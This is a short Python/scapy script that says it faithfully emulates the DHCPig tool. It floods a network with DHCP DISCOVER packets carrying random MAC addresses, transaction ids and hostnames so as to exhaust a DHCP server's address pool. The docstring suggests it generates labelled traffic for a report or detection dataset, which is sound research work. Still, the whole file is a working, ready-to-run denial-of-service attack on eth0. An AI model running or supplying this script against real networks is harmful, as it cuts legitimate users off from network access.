#!/usr/bin/env python3
"""Source-faithful emulator of DHCPig (kamorin/DHCPig, legacy-final) DHCP-starvation DISCOVER flood:
each DISCOVER has a fresh random MAC and xid, the broadcast flag (0x8000), and pig.py's option set
(message-type=discover, param_req_list, max_dhcp_size 1500, client_id, random hostname). python3-scapy.
This is an emulator, not the original python2 tool; labelled synthetic-tool in the report."""
import sys, random, string
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, conf
conf.verb = 0
n = int(sys.argv[1]) if len(sys.argv) > 1 else 1000
pkts = []
for _ in range(n):
    mac = [0x00,0x16,0x3e,random.randint(0,0x7f),random.randint(0,0xff),random.randint(0,0xff)]
    macs = ":".join("%02x" % b for b in mac)
    xid = random.randint(1, 0x7fffffff)
    host = "".join(random.choice(string.ascii_uppercase + string.digits) for _ in range(8))
    opts = [("message-type","discover"),
            ("param_req_list",[1,121,3,6,15,119,252,95,44,46]),
            ("max_dhcp_size",1500),
            ("client_id", b"\x01" + bytes(mac)),
            ("lease_time",10000),
            ("hostname", host.encode()),
            "end"]
    p = (Ether(src=macs,dst="ff:ff:ff:ff:ff:ff")/IP(src="0.0.0.0",dst="255.255.255.255")/
         UDP(sport=68,dport=67)/BOOTP(chaddr=bytes(mac),xid=xid,flags=0x8000)/DHCP(options=opts))
    pkts.append(p)
sendp(pkts, iface="eth0", inter=0.0005)
print("sent %d DHCP DISCOVER" % n)
